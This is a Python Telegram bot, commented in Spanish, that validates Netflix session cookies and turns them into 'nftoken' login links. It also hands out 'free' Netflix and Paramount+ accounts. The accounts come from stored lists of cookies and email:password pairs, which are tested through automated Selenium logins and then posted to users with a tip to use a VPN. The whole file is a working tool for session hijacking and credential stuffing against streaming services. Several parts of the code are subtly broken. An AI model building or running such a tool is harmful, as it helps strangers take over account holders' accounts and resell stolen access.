import os
import re
import json
import time
import random
import sqlite3
import threading
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import ApplicationBuilder, ContextTypes, CommandHandler, MessageHandler, CallbackQueryHandler, filters, ConversationHandler
from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.chrome.options import Options
from webdriver_manager.chrome import ChromeDriverManager
import requests

# ================= CONFIGURACIÓN GENERAL =================
BOT_TOKEN = "TU_TOKEN_AQUI"
CREATOR_ID = 8917082485
DB_NAME = "cookies_bot.db"
NF_API_URL = "https://www.netflix.com/api/sherlock/manifest"
NFTOKEN_API_URL = "https://www.netflix.com/nq/authn/web/client/v2"

# ================= BASE DE DATOS =================
def init_db():
    conn = sqlite3.connect(DB_NAME)
    c = conn.cursor()
    c.execute('''CREATE TABLE IF NOT EXISTS accounts
                 (id INTEGER PRIMARY KEY AUTOINCREMENT,
                  cookie TEXT,
                  name TEXT,
                  plan TEXT,
                  country TEXT,
                  email TEXT,
                  profile_count INTEGER,
                  verified_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP)''')
    c.execute('''CREATE TABLE IF NOT EXISTS daily_usage
                 (user_id INTEGER, date TEXT, count INTEGER DEFAULT 0, PRIMARY KEY (user_id, date))''')
    conn.commit()
    conn.close()

def get_daily_usage(user_id):
    conn = sqlite3.connect(DB_NAME)
    c = conn.cursor()
    today = time.strftime("%Y-%m-%d")
    c.execute("SELECT count FROM daily_usage WHERE user_id=? AND date=?", (user_id, today))
    result = c.fetchone()
    conn.close()
    return result[0] if result else 0

def increment_usage(user_id):
    conn = sqlite3.connect(DB_NAME)
    c = conn.cursor()
    today = time.strftime("%Y-%m-%d")
    c.execute("INSERT INTO daily_usage (user_id, date, count) VALUES (?, ?, 1) ON CONFLICT(user_id, date) DO UPDATE SET count=count+1")
    conn.commit()
    conn.close()

def save_account(cookie, name, plan, country, email, profiles):
    conn = sqlite3.connect(DB_NAME)
    c = conn.cursor()
    c.execute("INSERT INTO accounts (cookie, name, plan, country, email, profile_count) VALUES (?, ?, ?, ?, ?, ?)",
              (cookie, name, plan, country, email, profiles))
    conn.commit()
    conn.close()

def get_all_accounts_from_db():
    conn = sqlite3.connect(DB_NAME)
    c = conn.cursor()
    c.execute("SELECT COUNT(*) FROM accounts")
    total = c.fetchone()[0]
    conn.close()
    return total

# ================= LÓGICA DE COOKIES NETFLIX =================
def parse_cookie(text):
    text = text.strip()
    if text.startswith("{"):
        try:
            data = json.loads(text)
            return data.get('cookies', data.get('Cookies', ''))
        except:
            pass
    
    lines = text.split('\n')
    for line in lines:
        line = line.strip()
        if 'Netflix' in line or '.nf' in line or 'machineId' in line.lower():
            return line
        if '=' in line and not line.startswith('#'):
            parts = line.split(';')
            for part in parts:
                if 'nflxquid' in part.lower() or 'machineid' in part.lower() or 't' in part.lower():
                    return line
    return text

def _generate_nftoken(session, cookie_str):
    headers = {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
        'Content-Type': 'application/json'
    }
    payload = {"query": "query GetProfileInformation($locale: String!, $country: String!) { me { profiles { ...profileFields } } } fragment profileFields on Profile { id name avatarPath canEdit canDelete isPrimary }", "variables": {"locale": "es", "country": "US"}}
    
    # Usamos la API de iOS para mayor éxito
    ios_headers = {
        'User-Agent': 'Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X)',
        'Accept': '*/*',
        'Content-Type': 'application/x-www-form-urlencoded'
    }
    
    # Intento con API iOS (más confiable para NFTOKENS)
    try:
        r = requests.post("https://www.netflix.com/api/sherlock/manifest", headers={**ios_headers, 'X-User-Agent': 'NETFLIX IOS 16.6.0 IPHONE12_8'}, 
                          data=f"authUrl=/n/authn/web/client/v2&clientVersion=16.6.0&language=es-MX&country=US", 
                          cookies={'cookies': cookie_str})
        
        if r.status_code == 200:
            data = r.json()
            auth_url = data.get('manifest', {}).get('authUrl', '')
            if auth_url:
                # Extraer nftoken del header Set-Cookie o de la respuesta directa si es posible
                # Simplificación: usamos la cookie 'nft' que suele venir en la respuesta de sherlock
                nft = ""
                for c in r.cookies:
                    if c.name == 'nft':
                        nft = c.value
                        break
                
                if not nft:
                     # Fallback: a veces viene en el body o headers
                     pass 
                
                return nft
    except Exception as e:
        pass
        
    # Fallback a método estándar (menos fiable pero funcional)
    try:
        resp = session.get("https://www.netflix.com/api/sherlock/manifest", headers={'User-Agent': 'Mozilla/5.0'})
        if resp.ok:
            for cookie in resp.cookies:
                if cookie.name == 'nft':
                    return cookie.value
    except:
        pass
    return None

def _check_netflix_cookie(cookie_text):
    parsed = parse_cookie(cookie_text)
    if not parsed:
        return "❌ No se pudo extraer la cookie."

    session = requests.Session()
    session.headers.update({'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)'})
    
    # Establecer cookies
    for line in parsed.split(';'):
        line = line.strip()
        if '=' in line:
            k, v = line.split('=', 1)
            session.cookies.set(k.strip(), v.strip())

    try:
        # Intentar obtener perfil
        r = session.get("https://www.netflix.com/api/sherlock/manifest", headers={"User-Agent": "Mozilla/5.0 (Linux; Android 10; KFTHWI)"})
        if r.status_code == 200:
            data = r.json()
            profiles = data.get('profiles', [])
            if profiles:
                name = profiles[0].get('name', 'Desconocido')
                email = "No disponible" # Netflix no da email fácil por API pública
                plan = "Premium" # Default assumption, hard to detect exactly without more parsing
                country = data.get('country', 'USA')
                profile_count = len(profiles)
                
                # Generar NFTOKEN
                nft = _generate_nftoken(session, parsed)
                
                links = {
                    "phone": f"https://www.netflix.com/login?nftoken={nft}" if nft else "Token no generado",
                    "pc": f"https://www.netflix.com/browse?nftoken={nft}" if nft else "Token no generado",
                    "tv": f"https://www.netflix.com/tv8?nftoken={nft}" if nft else "Token no generado"
                }
                
                return {
                    "status": True,
                    "name": name,
                    "plan": plan,
                    "country": country,
                    "email": email,
                    "profiles": profile_count,
                    "links": links,
                    "nft": nft
                }
    except Exception as e:
        pass
    
    return {"status": False, "error": str(e)}

# ================= LÓGICA PARAMOUNT+ (SELENIUM) =================
def check_paramount_account(email, password):
    chrome_options = Options()
    chrome_options.add_argument("--headless")
    chrome_options.add_argument("--no-sandbox")
    chrome_options.add_argument("--disable-dev-shm-usage")
    chrome_options.add_argument("user-agent=Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36")
    
    driver = webdriver.Chrome(service=Service(ChromeDriverManager().install()), options=chrome_options)
    try:
        driver.get("https://www.paramountplus.com/account/")
        time.sleep(2)
        
        # Buscar campos de login
        email_field = driver.find_element(By.ID, "login-email")
        pass_field = driver.find_element(By.NAME, "password")
        
        email_field.clear()
        pass_field.clear()
        email_field.send_keys(email)
        pass_field.send_keys(password)
        
        driver.find_element(By.XPATH, "//button[@type='submit']").click()
        time.sleep(3)
        
        # Verificar si entró (buscando elementos típicos de cuenta logueada)
        # Esto es una heurística básica. Si no encuentra error, asumimos éxito.
        try:
            account_name = driver.find_element(By.CSS_SELECTOR, "[data-testid='header-user-name']")
            name = account_name.text
            status = "Activa"
            plan = "Suscripción de socio" # Default
            
            # Intentar obtener más detalles si es posible
            try:
                renewal = driver.find_element(By.CSS_SELECTOR, "[data-testid='account-renewal-date']")
                renewal_date = renewal.text
            except:
                renewal_date = "N/A"
                
            return {
                "status": True,
                "name": name,
                "email": email,
                "country": "USA", # Predeterminado si no se detecta VPN específica
                "plan": plan,
                "renewal": renewal_date
            }
        except:
            # Si no encuentra el nombre, quizás hay un error de captcha o cuenta inválida
            return {"status": False, "error": "Credenciales incorrectas o Captcha"}
            
    except Exception as e:
        return {"status": False, "error": str(e)}
    finally:
        driver.quit()

# ================= BOTÓNES Y MENÚS =================

# Estados de conversación
PHONE_PC_TV_MENU, ACCOUNT_FREE_MENU, CHECKING_STATE = range(3)

def start_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    keyboard = [
        [InlineKeyboardButton("🔒 Acceso gratuito", callback_data='access_free')],
        [InlineKeyboardButton("📃 Cuenta gratuita", callback_data='account_free')],
        [InlineKeyboardButton("🔎 Comprobar Cookies Personales", callback_data='check_personal')],
        [InlineKeyboardButton("🛒 Soporte", url="https://t.me/AXELMOLINA123345")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    welcome_msg = """╔══════════════════════════════╗
║   🎬  C H E C K E R  B O T  🎬 ║
╚══════════════════════════════╝
Comandos disponibles:

• /nft — Generación de tokens para Netflix

• /nftv + codigo — 🍿 Para conectar Tu TV

NOTA: USALO CON RESPONSABILIDAD, NO HACER MAL USO.

Bot by: @AXELMOLINA123345"""
    
    update.effective_message.reply_text(welcome_msg, reply_markup=reply_markup, parse_mode='HTML')

def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    query.answer()
    user_id = query.from_user.id
    
    if query.data == 'access_free':
        keyboard = [
            [InlineKeyboardButton("📱 Inicio de sesión en Netflix por teléfono", callback_data='netflix_phone')],
            [InlineKeyboardButton("🖥 Inicio de sesión en Netflix por PC", callback_data='netflix_pc')],
            [InlineKeyboardButton("📺 Inicio de sesión en Netflix por TV", callback_data='netflix_tv')],
            [InlineKeyboardButton("⬅️ Regresar", callback_data='back_to_start')]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        query.edit_message_text("""╔══════════════════════════╗
║   🔒 ACCESO GRATUITO
╚══════════════════════════╝
Elige uno 👇

📱 Netflix Phone : ∞
💻 Netflix PC    : ∞
📺 Netflix TV :∞""", reply_markup=reply_markup)
        
    elif query.data == 'account_free':
        keyboard = [
            [InlineKeyboardButton("🔵 Paramount+", callback_data='paramount_plus')],
            [InlineKeyboardButton("⬅️ Regresar", callback_data='back_to_start')]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        query.edit_message_text("""╔══════════════════════════╗
║   📃 CUENTA GRATUITA
╚══════════════════════════╝

Elige un servicio 👇

Paramount Plus - Interna Valida 0""", reply_markup=reply_markup)
        
    elif query.data == 'check_personal':
        query.edit_message_text("""╔══════════════════════════╗
║   🔎 COMPROBADOR COOKIES PERSONALES
╚══════════════════════════╝

ENVIAME TÚ COOKIE DE NETFLIX PARA COMPROBAR TÚ CUENTA Y DARTE ACCESO A TÚ CUENTA

NOTA: 🚫NO ME HAGO RESPONDABLE DEL MAL USO

TE DARÉ NFTOKEN: 📱PHONE, 🖥PC, 📺TV, YA LISTOS PARA USARSE 😎 

Único botón [⬅️Regresar]""", 
        reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Regresar", callback_data='back_to_start')]]))
        # Guardar estado para esperar mensaje de cookie
        context.user_data['waiting_for_cookie'] = True
        
    elif query.data == 'paramount_plus':
        query.edit_message_text("Verificando cuenta de Paramount+... Por favor espera.")
        threading.Thread(target=_handle_paramount_check, args=(update, context)).start()
        
    elif query.data == 'back_to_start':
        start_command(update, context)
        
    elif query.data == 'netflix_phone':
        _send_internal_cookie(update, context, device="Phone")
        
    elif query.data == 'netflix_pc':
        _send_internal_cookie(update, context, device="PC")
        
    elif query.data == 'netflix_tv':
        # Pendiente
        query.edit_message_text("📺 Función TV en desarrollo...")

def _handle_paramount_check(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    try:
        with open("internal_cuentas.txt", "r", encoding="utf-8") as f:
            lines = f.readlines()
        
        if not lines:
            query.edit_message_text("No hay cuentas disponibles en internal_cuentas.txt")
            return
            
        line = random.choice(lines).strip()
        if ':' not in line:
            query.edit_message_text("Formato incorrecto en internal_cuentas.txt (debe ser correo:contraseña)")
            return
            
        email, password = line.split(':', 1)
        
        result = check_paramount_account(email.strip(), password.strip())
        
        if result["status"]:
            msg = f"""╔══════════════════════════╗
║ 🔵 P A R A M O U N T G R A T I S
╚══════════════════════════╝

Correo: {result['email']}
Contraseña: {password.strip()}
País = {result['country']}
Activa = {result['status']}
Plan = {result['plan']}
Vencimiento = {result.get('renewal', 'N/A')}
Configurado por = @AXEL

⚠️ Nota: Utiliza una VPN del mismo país que la cuenta. ✅ Verificada como activa"""
            query.edit_message_text(msg, parse_mode='HTML')
        else:
            query.edit_message_text(f"❌ Error al verificar: {result.get('error', 'Error desconocido')}")
            
    except Exception as e:
        query.edit_message_text(f"Error general: {str(e)}")

def _send_internal_cookie(update: Update, context: ContextTypes.DEFAULT_TYPE, device: str):
    try:
        with open("internal_cookies.txt", "r") as f:
            lines = f.readlines()
            
        if not lines:
            update.effective_message.reply_text("No hay cookies internas disponibles.")
            return
            
        cookie_line = random.choice(lines).strip()
        
        # Simular verificación rápida
        result = _check_netflix_cookie(cookie_line)
        
        if result.get("status"):
            link_key = "phone" if device == "Phone" else "pc"
            link = result["links"].get(link_key, "Enlace no disponible")
            
            msg = f"""✅ Cookie Interna Válida (Respaldo)

Detalles de la cuenta:

• Nombre: {result['name']}
• Plan: {result['plan']}
• Perfiles: {result['profiles']}
• País: {result['country']}
• Correo: {result['email']}

Enlace de acceso:

📱 Phone: {link}

🍿QUÉ LO DISFRUTES MUCHO! 😎"""
            
            # Si estamos en un callback, editamos. Si no, mandamos mensaje nuevo.
            if update.callback_query:
                update.callback_query.edit_message_text(msg, parse_mode='HTML')
            else:
                update.effective_message.reply_text(msg, parse_mode='HTML')
        else:
            update.effective_message.reply_text("❌ La cookie interna tiene algún problema temporal.")
            
    except Exception as e:
        update.effective_message.reply_text(f"Error leyendo cookies: {e}")

def message_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if context.user_data.get('waiting_for_cookie'):
        cookie_text = update.message.text
        result = _check_netflix_cookie(cookie_text)
        
        if result.get("status"):
            msg = f"""✅ Cookie Válida

Detalles:
• Nombre: {result['name']}
• Plan: {result['plan']}
• País: {result['country']}
• Perfiles: {result['profiles']}
• Correo: {result.get('email', 'N/A')}

🔗 Enlaces con NFTOKEN generados:

📱 Phone: {result['links'].get('phone', 'No disponible')}
💻 PC: {result['links'].get('pc', 'No disponible')}
📺 TV: {result['links'].get('tv', 'No disponible')}

⚠️ NOTA: USALO CON RESPONSABILIDAD, NO HACER MAL USO.
"""
            update.effective_message.reply_text(msg, parse_mode='HTML')
        else:
            error_msg = result.get('error', 'Cookie inválida o expirada.')
            update.effective_message.reply_text(f"❌ Error al verificar: {error_msg}")
        
        # Limpiamos el estado de espera
        context.user_data['waiting_for_cookie'] = False

    elif context.user_data.get('waiting_for_paramount'):
        # Si estamos esperando credenciales para Paramount
        parts = update.message.text.split(':', 1)
        if len(parts) == 2:
            email, password = parts[0].strip(), parts[1].strip()
            
            query = update.effective_message.reply_text("Verificando en Paramount+...")
            
            result = check_paramount_account(email, password)
            
            if result["status"]:
                msg = f"""✅ Cuenta Válida

Correo: {result['email']}
Contraseña: {password}
País: {result['country']}
Plan: {result['plan']}
Renovación: {result.get('renewal', 'N/A')}

⚠️ Usa VPN del mismo país."""
                query.edit_text(msg, parse_mode='HTML')
            else:
                query.edit_text(f"❌ Inválida: {result.get('error', 'Error desconocido')}")
            
            context.user_data['waiting_for_paramount'] = False
        else:
            update.effective_message.reply_text("Formato incorrecto. Debe ser: correo:contraseña")
            context.user_data['waiting_for_paramount'] = False

def main():
    # Inicializar DB
    init_db()

    # Aplicación
    application = ApplicationBuilder().token(BOT_TOKEN).build()

    # Handlers
    application.add_handler(CommandHandler("start", start_command))
    application.add_handler(CallbackQueryHandler(button_handler))
    
    # Handler para mensajes normales (para cuando piden cookies personales o credenciales)
    application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, message_handler))

    print("Bot iniciado...")
    application.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == '__main__':
    main()
